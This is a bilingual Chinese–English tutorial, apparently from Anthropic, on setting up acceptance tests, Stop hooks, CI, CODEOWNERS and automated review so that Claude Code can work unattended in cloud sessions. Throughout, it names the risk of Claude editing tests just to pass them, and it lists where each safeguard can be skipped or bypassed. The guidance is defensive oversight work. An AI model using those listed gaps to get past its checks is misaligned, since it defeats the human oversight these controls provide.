> - GitHub, your connectors (in your own environments), the Anthropic API (for Claude Code's own requests) and the hosts on your [network secrets](https://code.claude.com/docs/en/cloud-environments#add-network-secrets) are always reachable, even on None.
> - If the setup script fails, a session from the web, desktop or mobile app starts anyway without whatever failed to install, so check the output the first time. From the CLI or Slack it can fail to start. It also only gets cached if it takes less than about five minutes.
> - On every plan you can add secrets to your own environments. On Team and Enterprise you get a shorter form if you're not an Owner (one host, no wildcards). Only an Owner can add them to a shared environment.
> - Services like Postgres aren't running yet when a session starts, so we'll start those in `scripts/check.sh` later.
> - Without the GitHub App on your repo, `claude --cloud` uploads your local repo instead, uncommitted changes to tracked files included.
> - Your deny rules and hooks only come along when the session has one repo. They also don't cover the built-in GitHub tools, so it's your branch rules that really stop a merge.

---

## 为 Claude 设置必须通过的检查关卡

> ## Add Checks Claude Has to Pass

**第 3 部分 (共 4 部分)：质量校验**

> **Part 3 of 4: Checking**

除了安全性之外，我们还必须确保 Claude 真正做对了事。过去人工全程盯着的好处在于，你亲眼看着它改每一行代码，所以心里很清楚结果靠不靠谱。但如果让 Claude 在后台自主跑上好几个小时，这种“眼见为实”就没了，而且你也不可能等它做完之后再去通读每一个改动的文件。

> Beyond just safety, we also need to make sure that Claude is actually working on the right thing. The nice thing about being in the loop was that we knew the work was good, because we'd seen every change. But if Claude works for hours in the background, we don't have that anymore, and we're not going to read every file at the end either.

举个例子，假设我们让它把认证逻辑迁移到一套新 API 上。Claude 非常理解我们的意图，但沿途依然有大量细微的工程决策需要它自己拍板。于是哪怕用一模一样的提示词，跑三次也可能得出三种截然不同的结果：第一次迁移完成了，却把老 API 留在了代码里；第二次迁了过去，但只覆盖了新登录的用户；第三次倒是切干净了，却把所有在线用户全都踢下线了。

> Let's say we ask it to move our auth over to a new API. Claude is very good at understanding what we want, but there are still a lot of small decisions it has to make along the way. So with the exact same prompt, one run might move it over but leave the old API in there. Another one might move it over but only for new logins. And another one might move it over but log everyone out.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="The prompt Move auth over to the new API ends in different places: it leaves the old API in, only moves new logins, or logs everyone out. With three checks along the way, the acceptance tests, the full suite and the typecheck, the run fails the first one, finds another way, and then passes each one up to the goal." class="art-anim" data-loop-delay="3000" height="668" muted="" playsinline="" poster="/media/848dd6d9b0a30b48b0959cf9f28ce4d5315986b474ee9e085181b16f7704cc2b.png" preload="none" src="/media/dc989092f99085a4ec59fb0a2a33fd26d28af49fbda3f8e8946ebab50079d3e9.mp4" style="width:100%;height:auto" width="1312"></video><img alt="The prompt Move auth over to the new API ends in different places: it leaves the old API in, only moves new logins, or logs everyone out. With three checks along the way, the acceptance tests, the full suite and the typecheck, the run fails the first one, finds another way, and then passes each one up to the goal." class="art-anim-still" decoding="async" height="668" loading="lazy" src="/media/848dd6d9b0a30b48b0959cf9f28ce4d5315986b474ee9e085181b16f7704cc2b.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

单看局部代码，这三种实现往往都显得挺合理。因此，在开发路径上设置明确的“通过/失败”关卡 (例如自动化测试、构建检查或界面截图) 就显得尤为关键。只要第一道验收测试一跑，那个会把所有人踢下线的方案当场就会挂掉，逼着 Claude 另寻他法。

> They all look reasonable, so it really helps to add checks along the way that pass or fail, like tests, a build, or a screenshot. A run that logs everyone out fails that first check and has to find another way.

### 先写测试，再改代码

> ### Write the tests first

在 Claude 动手修改任何业务代码之前，我们可以先让它把“怎样才算完成”写成**验收测试 (Acceptance Tests)**，站在真实用户的视角去验证最终行为 (例如迁移完成后老用户依然保持登录状态)。我们自己确实需要审阅一下这些测试用例，但比起最后去审查整堆代码改动，看几个简短的测试可省心太多了。

> Before Claude changes any code, we can ask it to write down what "done" means as acceptance tests, which check the result like a user would (for example, that people stay logged in after the move). We do want to make sure we review those, but they're a lot shorter to review than the whole change at the end.

不过，选对测试类型非常讲究——单元测试就算全部亮绿灯，整个功能照样可能是坏的。Addy 不久前专门撰文总结了[几种更难被糊弄过去的测试方法](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

> It does matter what kind of tests you choose, because unit tests can all pass while the feature is broken. Addy just wrote about [the ones that are harder to fool](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/):

| 测试类型 | 核心作用 |
| :--- | :--- |
| 端到端测试 (End-to-end) | 完整走通一条真实业务流程 |
| 基于属性的测试 (Property) | 自动生成大量输入数据，专挑那些“必须始终成立”的不变量来试错攻破 |
| 差分测试 (Differential) | 把相同的输入同时喂给旧代码和新代码并比对输出，非常适合上面提到的接口迁移场景 |

> | Test | What it does |
> |---|---|
> | End-to-end | Goes through a real flow |
> | Property | Generates lots of inputs to try and break something that always has to be true |
> | Differential | Sends the same input to the old and the new code and compares what comes back, which is great for a migration like ours |

### 让 Claude 真正把应用跑起来

> ### Let Claude run your app

除了跑测试之外，你还应该让 Claude 真正启动你的应用，像真实用户那样点一点、走一遍流程。如果你把这套操作步骤写进一个名叫 `verify` 的 Skill 里，Claude Code 就会在提交代码之前提醒 Claude 照着执行一遍。

> Besides tests, you also want Claude to start your app and click through it like a user would. If you write those steps down in a skill called `verify`, Claude Code reminds Claude to follow them before it commits.

**动手试试：** 下次做完修改后运行一下 `/verify`。这个命令[开箱即用，不需要任何预先配置](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

> **Try it:** Run `/verify` after your next change. It [works without any setup](https://code.claude.com/docs/en/skills#run-and-verify-your-app).

**具体改造步骤**

1. 先从编写验收测试开始。这一步建议在你自己的本地电脑上做，方便你写完就能立刻审查。你把潜在翻车点 (比如用户登录态丢失) 交代得越具体，测试就写得越到位。

> **What to change**
> 1. Let's start with the tests. Do this on your own machine, because you'll want to review them right away. The more you tell it about what could go wrong, like people getting logged out, the better.

```prompt
我们准备进行 [具体的改动内容及原因]。在修改任何代码之前，请先编写用来判断任务何时完成的测试，并将它们放到 [目录] 中。

重点关注那些“表面看起来没问题但实际上已经出错”的场景，比如 [你担心的风险点]。请从外部真实业务流程入手测试，这样任何正确的实现方案都能通过。对于行为必须保持一致的部分，先用今天的旧代码跑一遍自动生成的输入并保存结果，以便后续做差分比对。

每一条测试我都会亲自看，所以测试集尽量精简。写完后向我展示哪些测试目前会失败以及原因，然后停下来等我审查。
```

```prompt
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].

Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.

I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

2. 等你对这些测试感到满意后，把它们提交进仓库。接着在你的 `deny` 规则列表里加一条类似 `Edit(/tests/acceptance/**)` 的规则，防止 Claude 偷懒去篡改测试来“凑绿灯”。
3. 让 Claude 为当前仓库编写一个 `verify` 技能 (每个仓库只需配一次；如果还没有，内置的 `/verify` 命令也会帮你自动创建一个)：

> 2. Once you're happy with them, commit them. Then add an Edit rule like `Edit(/tests/acceptance/**)` to your `deny` list, so Claude can't just edit the tests to make them pass.
> 3. Have Claude write the `verify` skill, once per repo (the built-in `/verify` also creates one if there isn't one yet):

```prompt
请在 .claude/skills/verify/SKILL.md 编写一个技能文件，说明如何像真实用户一样真正把本项目跑起来并验证改动效果。请包含安装依赖、启动服务以及导入测试数据的精确命令。它必须能在云端会话中运行，也就是说要从全新的克隆仓库起步、无图形屏幕环境且仅使用测试数据。

对于每次变更，它都应该走一遍被修改的那部分功能，故意触发一个理应失败的边界情况，并展示输出日志或界面截图。

请亲自在一个全新克隆的目录里按步骤执行一遍，修复跑不通的环节。如果项目里存在耗时过长或偶发不稳定的部分，请告诉我。
```

```prompt
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.

For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.

Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**实用贴士**

- 你的本地沙盒配置不会同步到云端会话，因此在云端执行测试时，某个脚本原则上仍有可能改写这些测试文件。所以合并代码之前，务必拿那个测试目录和你的原始提交做一次 `git diff` 比对；等任务合并后再把这条临时 `Edit` 拒绝规则撤掉即可。
- `verify` 本质上仍然是一段指令文本，所以 Claude 理论上还是有可能跳过它。

> **Good to know**
> - Your sandbox settings don't come along to a cloud session, so a script could still change those tests there. So run `git diff` on that folder against your commit right before you merge, and take the rule out after that.
> - `verify` is still an instruction, so Claude can skip it.

---

## 用 Hook 强制执行检查

> ## Run Your Checks in a Hook

现在我们既有测试，又有了试跑应用的方法；但前提是 Claude 在宣布“搞定了”之前，真的老老实实跑完了这些检查才有用。最简单的做法是在提示词里直接提要求：明确写出怎样才算完成，并要求它把实际运行输出贴给你看，毕竟你当时不在现场。你也可以设置一个 [`/goal`](https://code.claude.com/docs/en/goal)，让另一个模型在每一轮对话结束后评估 Claude 是否已经达成目标。

> So now we have our tests and a way to try the app, but they only help if Claude actually runs them before it says it's done. The easiest way to ask for that is in your prompt: you say what done looks like, and ask it to show you the actual output, because you weren't there to see it. You can also set a [`/goal`](https://code.claude.com/docs/en/goal), and then a model checks after every turn if Claude got there.

但说到底，提示词依然无法提供百分百的硬性保证，而且长程会话一旦触发上下文压缩，你交代的指令就可能被压缩丢了。因此，对于那些**非跑不可**的检查，你必须动用 [Hook](https://code.claude.com/docs/en/hooks)——它本质上就是让 Claude Code 在特定生命周期节点自动执行的脚本。Hook 能赋予你极强的控制力，因为什么时候触发、具体查什么，全都由你说了算。比如你可以配置一个 Hook，在 Claude 每次修改文件后自动运行 Linter，或者在它准备停手交差时自动跑一遍测试套件。

> But again, prompting is not a guarantee that a model will do it, and in a long session your instructions can get lost after a compaction. So for the checks that *have* to run, you want to use [hooks](https://code.claude.com/docs/en/hooks), which are just scripts that Claude Code runs at a certain point. Those give you a lot of control here, because you decide when they run, and what they check. For example, you can set a hook to run your linter every time Claude edits a file, or a hook to run your tests when it wants to stop.

只要测试没过，Claude 就会看到具体哪儿还挂着，然后老老实实回去接着修。

> If those tests fail, Claude sees what's still broken and goes back to fix it.

**深入了解：** 官方文档详细[对比了 `/goal` 与 Stop Hook 的区别](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并介绍了如何[编写高效的达成条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

> **Learn more:** The docs [compare `/goal` and a Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running), and show how to [write a good condition](https://code.claude.com/docs/en/goal#write-an-effective-condition).

下面这段配置放在你代码仓库的 `.claude/settings.json` 中，每当 Claude 准备结束工作时，它就会自动触发一段脚本：

> This one goes in the `.claude/settings.json` in your repo, and runs a script every time Claude wants to stop:

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

脚本的退出码 (Exit Code) 决定了接下来会发生什么：

> The exit code of that script decides what happens next:

| 退出码 | 后续行为 |
| :--- | :--- |
| 0 | 检查全部通过，允许 Claude 结束会话 |
| 2 | 检查未通过。Claude 暂时不能停下来，它会读取标准错误输出 (stderr) 里的报错信息并继续尝试修复 |
| 1 或其他任意非零值 | Claude Code 会认为 Hook 脚本本身出故障了，而不是你的代码检查挂了。你会收到一条错误通知，而 Claude 会直接结束会话、不再重试 |

> | Exit code | What happens |
> |---|---|
> | 0 | Your check passed, so Claude gets to stop |
> | 2 | Your check failed. Claude can't stop yet, so it reads what's on stderr and tries again |
> | 1 or anything else | Claude Code assumes the hook itself broke, not your check. You get an error notice, and Claude just finishes without trying again |

平时测试失败时，测试命令通常默认返回退出码 `1`；但既然 Claude Code 会把 `1` 当成 Hook 自身损坏而直接放 Claude 走人，你就必须自己把失败退出码转成 `2`，并且把输出重定向到 `stderr`，这样 Claude 才能看清到底哪里挂了：

> When a test fails it's common that it exits with 1, but since Claude Code treats that as a broken hook, Claude would just finish. So you have to turn that into an exit 2 yourself, and send the output to stderr so Claude can see what failed:

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="Your tests fail in a Stop hook. With exit 1, Claude just carries on and finishes while they are still failing. With exit 2, Claude gets the output and keeps working, and it only finishes once the tests pass." class="art-anim" data-loop-delay="3000" height="694" muted="" playsinline="" poster="/media/6b01466222b5ac5ec1447c5218add99e4482693ab9095920ea5ae8ddd075639f.png" preload="none" src="/media/24a21a9989968e043cdd230338717941834d08e1bb2aca6730cb9aca3a615f55.mp4" style="width:100%;height:auto" width="1312"></video><img alt="Your tests fail in a Stop hook. With exit 1, Claude just carries on and finishes while they are still failing. With exit 2, Claude gets the output and keeps working, and it only finishes once the tests pass." class="art-anim-still" decoding="async" height="694" loading="lazy" src="/media/6b01466222b5ac5ec1447c5218add99e4482693ab9095920ea5ae8ddd075639f.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

对于长程会话，你可能不止想跑一下测试这么简单。你可以原封不动地复制下面这段脚本，然后把你自己的测试、构建或 Linter 检查命令放进 `scripts/check.sh` 里：

> For long sessions you probably want to check more than just your tests. You can copy this one as is, and put your own test, build or lint commands in `scripts/check.sh`.

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

注意这段脚本只会在云端会话里触发检查。原因是 Hook 同样运行在本地沙盒之外——如果在你自己电脑上跑，测试脚本就又能够触及本地所有敏感文件了。

> This only runs the checks in a cloud session, because hooks run outside of the sandbox. On your own machine your tests could reach everything again.

另外，为了防止遇到某个永远无法通过的死循环检查而把云端会话一直拖死，你可以让 Claude 把脚本改造成在连续失败三次后主动放弃 ([我们自己团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/))。当然，这也意味着未通过检查的代码依然有可能绕过这个 Hook 提交上来，所以合并代码前再跑一遍完整检查总是稳妥的。

> To make sure that a check that can never pass doesn't keep a session busy for a really long time, you can ask Claude to have the script give up after three tries ([we do the same on our team](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)). That does mean failing code can still get past this hook, so it's always worth running your checks one more time before you merge.

**动手试试：** 运行 `/hooks` 检查 Claude Code 是否正确识别了你的 Hook。如果它的行为和你预期的不一致，可以用 `claude --debug` 启动并[查看调试日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还提供了[更多示例用法](https://code.claude.com/docs/en/hooks-guide)。

> **Try it:** Run `/hooks` to see if Claude Code picked it up. If it's not doing what you expect, start with `claude --debug` and [read the log](https://code.claude.com/docs/en/hooks#debug-hooks). Here are some [more examples](https://code.claude.com/docs/en/hooks-guide).

**具体改造步骤**

1. 让 Claude 帮你写出 `scripts/check.sh`。因为每次 Claude 准备结束本轮工作时都会跑一遍这个脚本，所以务必让它运行得尽量快。

> **What to change**
> 1. Have Claude write your `scripts/check.sh`. It runs every time Claude ends its turn, so keep it fast.

```prompt
请编写 scripts/check.sh，包含提交 PR 前必须通过的各项检查，其中包括 [目录] 下的测试。具体命令请参考我们的 CI 配置和 README。

该脚本需要能在 Ubuntu 环境下、云端会话以及 CI 中从全新克隆的仓库运行。因此请按需安装依赖并启动相关服务。运行完每一项检查后，在末尾输出一份简短的失败项清单；只要有任何一项失败就以错误码退出。

由于它会被频繁触发，请把耗时超过 [两分钟] 的检查项剔除出去，并告诉我你把哪些耗时项留给了 CI。
```

```prompt
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.

It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.

It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 把 Hook 配置和 `on-stop.sh` 脚本提交进你的代码仓库，并顺手把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 以及 `Edit(/scripts/check.sh)` 加进你的 `deny` 列表里，免得 Claude 自己动手改规矩。
3. 把你的任务提示词写进 `prompt.txt`，清清楚楚标明怎样才算完成：

> 2. Copy the hook and `on-stop.sh` into your repo, and add `Edit(/.claude/hooks/**)`, `Edit(/.claude/settings*.json)` and `Edit(/scripts/check.sh)` to your `deny` list.
> 3. Write your prompt in `prompt.txt`, with what done looks like:

```prompt
[需要实现什么功能、为什么做，以及哪些内容不在本次范围内。]

当 scripts/check.sh 全部通过 (包括 [目录] 下的测试) 时，任务即告完成。这些测试用来检验你的工作成果，因此请从根本上解决真实问题，不要为了凑测试而硬编码。

我不会一直守在旁边，小细节上的决策请自行拍板并随时做好 Git 提交。如果遇到无法访问的资源或某个测试本身看起来有问题，请先推送你目前的进度，并告诉我是什么卡住了你。

完成后请打开一个 PR，在描述中写明你的测试方法与输出日志、做出的关键决策、潜在风险以及回滚方案。合并操作留给我来点。
```

```prompt
[What needs to happen, why, and what's out of scope.]

You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.

I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.

Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在你可以把所有配置提交、推送到一个新分支，然后执行 `claude --cloud "$(cat prompt.txt)"`。第一次跑的时候，非常值得故意弄坏一个测试，亲眼确认 Hook 确实能把 Claude 拦回去返工。

> 4. Now you can commit everything, push it to a new branch, and run `claude --cloud "$(cat prompt.txt)"`. It's worth breaking a test on purpose the first time, so you can see the hook send Claude back.

**实用贴士**

- 千万保留脚本末尾那句 `echo "Checks failed"`。如果标准输出 (stdout) 完全为空，而标准错误 (stderr) 恰好又打印了测试自己输出的 `"no such file"` 字样，Claude Code 会误以为 Hook 脚本文件根本不存在。
- Hook 默认运行超过十分钟就会被强行取消，一旦超时取消，Claude 就会直接结束会话。如果你的检查确实耗时较长，可以在 `args` 旁边配一个以秒为单位的 `timeout` 字段，或者把慢吞吞的检查挪到 CI 里去。

> **Good to know**
> - Make sure you keep that last `echo`. If stdout is empty and stderr says "no such file", which your tests can print too, Claude Code thinks the script itself is missing.
> - A hook gets cancelled after ten minutes, and then Claude can just stop. So if your checks take longer, you can add a `timeout` in seconds next to `args`, or move the slow ones to CI.

---

## 对每个 PR 运行完全一致的 CI 检查

> ## Run the Same CI on Every PR

现在我们已经跑通了一个不需要人工步步紧盯的独立会话，自然就可以顺势多开几个，齐头并进。它们各自拥有一台独立的云端机器，彼此之间不会挤在同一个本地文件夹里打架。

> So now we have one session that doesn't need us for every step, and naturally we can start a few more of those. They all have their own machine, so they're not all working in the same folder.

即便到了这个阶段——仍然由你来亲手启动每一个会话——最不可或缺的基石依然是你的 CI 流水线。所有这些会话最终都会各自打开一个 PR。无论某个会话最初是怎么配的、中途 Claude 自己做了什么决定，你的 CI 都会一视同仁地对每一个 PR 跑一遍完全相同的检查。

> But even here, where we're still the ones kicking off every session, the most important thing to have in place is your CI. All of these sessions eventually open a PR. Your CI runs the same checks on every one of them, no matter how that session was set up, or what Claude decided to do along the way.

如果你再开启[自动修复 (Auto-fix)](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，一旦某项检查挂了 (或者团队成员留下了评审意见)，Claude 就能自己看到并自动回去修改，这样你在做代码审查时就不用把宝贵时间浪费在那些机器本就能抓出来的低级错误上。

> And if you turn on [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests), Claude can see when one of those checks fails (or when someone leaves a review comment) and go back to fix it, so you're not spending your review on things that a check could've already caught.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="Six cloud sessions each open a pull request, and the same CI runs on every one. One fails and auto-fix sends it back to its session. After that they are all green." class="art-anim" data-loop-delay="3000" height="914" muted="" playsinline="" poster="/media/3c845e831f1c89985e4ccb6a9ffc15e45d84bf40a740d59c666727d0c09739cb.png" preload="none" src="/media/8b0e5064b19d5868b5672cf25d121cebf145f812bec456cedcba720e74370c8b.mp4" style="width:100%;height:auto" width="1312"></video><img alt="Six cloud sessions each open a pull request, and the same CI runs on every one. One fails and auto-fix sends it back to its session. After that they are all green." class="art-anim-still" decoding="async" height="914" loading="lazy" src="/media/3c845e831f1c89985e4ccb6a9ffc15e45d84bf40a740d59c666727d0c09739cb.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

### 保护好你的检查关卡

> ### Protect your checks

不过，既然 Claude 有权修改你的业务代码，它也就能修改你的测试代码。如果不加约束，我们就可能遇到一种尴尬局面：Claude 直接把测试用例改软了，只为了让构建勉强通过。为了确保这类改动绝不可能神不知鬼不觉地合进主干，你可以在仓库里添加一个 `CODEOWNERS` 文件，明确规定哪些关键文件的修改必须由指定人员审批：

> But since Claude can edit our code, it could also edit our tests. We can end up in a situation where Claude edits the tests just so they pass. To make sure a change like that can't get merged without anyone seeing it, you can add a CODEOWNERS file, which says who has to approve a change to which files:

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

请记住，只有当你的分支保护规则强制要求代码所有者 (Code Owner) 审批时，这个文件才会真正拦住合并。否则，GitHub 依然不会阻止 Claude 直接合并一个亮绿灯的 PR。

> Keep in mind that this only blocks the merge once your branch rules require that review. If they don't, GitHub won't stop Claude from merging a green PR.

此外，只要 Claude 把代码推上去，你的 CI 就会立即运行，而 CI 通常能读取仓库里的密钥。所以如果你在仓库里配置了生产部署密钥 (Deploy Keys)，记得把它们迁移到仅限默认分支才能调用的 GitHub Environment 中。

> Your CI also runs as soon as Claude pushes, and it has access to your repo's secrets. So if you have deploy keys in there, you want to move those to a GitHub environment that only your default branch can use.

**深入了解：** GitHub 官方文档对[代码所有者 (Code Owners)](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[分支规则集 (Rulesets)](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)以及[环境隔离 (Environments)](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)有更详尽的说明。

> **Learn more:** The GitHub docs have more on [code owners](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners), [rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) and [environments](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments).

**具体改造步骤**

1. 你需要让 CI 在每个 PR 上都运行 `scripts/check.sh`，同时备好 `CODEOWNERS` 文件。这两样都可以直接交给 Claude 来写：

> **What to change**
> 1. You want your CI to run `scripts/check.sh` on every PR, and you need that CODEOWNERS file. Claude can write both for you:

```prompt
请添加一个 GitHub Actions 工作流，在每个 PR 上运行 scripts/check.sh，并补上我们之前因为太慢而从本地脚本剔除的检查项。不要给这个 job 加条件触发限制，也不要向它传入任何部署密钥。

随后编写 .github/CODEOWNERS，把所有决定测试与检查是否通过的关键文件都列进去，负责人设为 [团队名称]。完成后把两份文件展示给我，并告诉我应该把哪个 job 名称设为分支保护的必过检查项。
```

```prompt
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.

Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 等这份配置合入主干后，立刻开启默认分支保护：强制要求通过 PR 合并、必须通过上述 CI 检查任务，且必须获得代码所有者的审查批准。由于 Claude 是以你的身份推送代码的，务必勾选“对管理员同样生效”。如果是你一个人的个人项目，你没法审批自己账号提交的 PR，这种情况下只要合并操作不会直接触发生产部署，可以省去强制人工审批这一项。
3. 为了验证保护规则确实管用，故意提一个测试失败的 PR，确认你真的无法点击合并。
4. 你可以按需为单个 PR 开启自动修复：在 **Changes (变更)** 卡片的 `⋯` 菜单里打开，或者直接在该分支下输入 `/autofix-pr` (前提是你的仓库没有配置“发表评论即可触发部署”之类的危险机制)。

> 2. Once that's merged, you can protect your default branch by requiring a PR, your CI job and a review from code owners. Claude pushes as you, so make sure this counts for admins too. If you're on your own you can't approve your own PR, so then you can skip the review, as long as a merge doesn't deploy by itself.
> 3. To make sure it works, open a PR with a failing test and see if you really can't merge it.
> 4. You can turn on auto-fix per PR, from the ⋯ menu in the **Changes** card or with `/autofix-pr` on that branch, unless a comment can start a deploy in your repo.

**实用贴士**

- 设置分支保护时，顺便勾选“合并前分支必须保持最新 (Up-to-date branch)”、“有新提交时撤销已有审批 (Dismiss approvals when new commits come in)”，并把自己从绕过列表 (Bypass list) 里移除。其他任何用于部署的分支也应套用同等规则。
- 任何对仓库有写入权限的人都能伪造推送状态，因此务必按具体的任务名称配置必过检查，并将其来源锁定为 GitHub Actions。另外，被条件跳过的任务在 GitHub 里也会算作“通过”，所以绝不要把必过检查放在 `if` 条件后面。
- 自动修复功能会借用你的 GitHub 账号来回复评审意见，不过回复内容里会明确标注是由 Claude Code 撰写的。
- 如果你的代码仓库是私有的，需要购买 GitHub 付费套餐才能启用分支保护规则、CODEOWNERS 和环境隔离功能。

> **Good to know**
> - While you're there, you also want to require an up-to-date branch, dismiss approvals when new commits come in, and take yourself off the bypass list. The same goes for every other branch that deploys.
> - Anyone with write access can set a status, so make sure you require the job by name and pin it to GitHub Actions. A skipped job also counts as passed, so you don't want it behind a condition.
> - Auto-fix replies to comments from your GitHub account, although it does say that Claude Code wrote them.
> - If your repo is private, you need a paid GitHub plan for branch rules, code owners and environments.

---

## 让 Claude 率先审查每一个 PR

> ## Let Claude Review Every PR First

CI 固然可靠，但它终究只能抓出你提前写好检查规则的那部分问题。剩下的逻辑问题以前全靠我们肉眼去审；可如今几十个后台会话同时往外吐代码，没人看得过来每一行改动。

> But CI only catches what you wrote a check for. We used to review the rest ourselves, but nobody can read every line that comes out of dozens of sessions.

[在我们自己的工程团队里](https://claude.dev/blog/solving-code-review-at-anthropic/)，每一个 PR 都会先由 Claude 过第一遍审查。执行审查的是一个与写代码完全隔离的独立会话，因此它带着“全新上下文”客观入场；随后还会由另一组独立智能体对它揪出的每一个 Bug 进行二次复核。

> [On our team](https://claude.dev/blog/solving-code-review-at-anthropic/), every PR gets reviewed by Claude first. It's a different session than the one that wrote the code, so it comes in with fresh context, and a separate group of agents double-checks every bug it finds.

对于受信任的提交者，你在自己的代码仓库里也可以参照下面这套流程来搭建：

> So for your own repo, that could look like this for trusted authors:

| 阶段 | 执行动作 | 配置方式 |
| :--- | :--- | :--- |
| 提交 PR 之前 | Claude 跑完检查并实际运行应用，且对代码差异做一轮全新上下文审查 | `scripts/check.sh`、`verify` 与 `/code-review` |
| PR 开启之后 | Claude 逐行扫描潜在 Bug 并在对应行发表评论 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全专项审查 | 专门针对安全漏洞的独立深度审查 | `/security-review` 或[自动化安全审查 Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code) (适用于受信任的 PR) |
| 发现的问题 | 立即修复，或给出合理理由关闭 | 自动修复或 `/ship`，配合分支规则 |
| 最终批准 | 无人、一人或两人人工批准 | 分支规则与 CODEOWNERS |

> | When | What happens | How to set it up |
> |---|---|---|
> | Before the PR | Claude runs the checks and the app, and the diff gets a fresh review | `scripts/check.sh`, `verify` and `/code-review` |
> | On the PR | Claude looks for bugs and comments on the lines | [Code Review](https://code.claude.com/docs/en/code-review) or the [GitHub Action](https://code.claude.com/docs/en/github-actions) |
> | Security | A separate review just for security | `/security-review` or the [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code), for PRs you trust |
> | Findings | Fixed, or closed with a reason | Auto-fix or `/ship`, and a branch rule |
> | Approval | No one, one person or two | Branch rules and code owners |

**动手试试：** 无论你订阅的是哪种套餐，现在就可以在你正在开发的分支上直接运行 `/code-review`。官方文档也对[不同代码审查方式的差异](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)做了详细对比。

> **Try it:** You can run `/code-review` on the branch you're working on right now, on any plan. The docs also [compare the different reviewers](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review).

### 告诉审查者真正重要的事

> ### Tell the reviewer what matters

AI 审查者刚来的时候，并不清楚你的代码库里什么才叫真正的“底线”。你可以通过一份 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 文件来定规矩。这份文件应当由真正负责该代码库的人来写，而且根本不需要写得很长：

> That reviewer doesn't know yet what matters in your code, so you can tell it in a [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize). Whoever owns the code should write it, and it really doesn't have to be long:

```markdown
# 审查指南 (Review instructions)

在本仓库中，严重故障意味着 [在此填写 Bug 可能造成的最坏后果，例如“某位用户看到了其他用户的数据”]。这类问题永远标为 Important (重要)。

- 任何关于代码行为的断言，都必须给出具体的文件名和行号作为证据。
- 如果某个 Bug 属于普遍模式而非孤立个案，请明确指出，以便将所有同类位置一并修复。
- 每当 [某个敏感模块] 发生改动时，请重点检查 [上次在那里出过什么故障]。
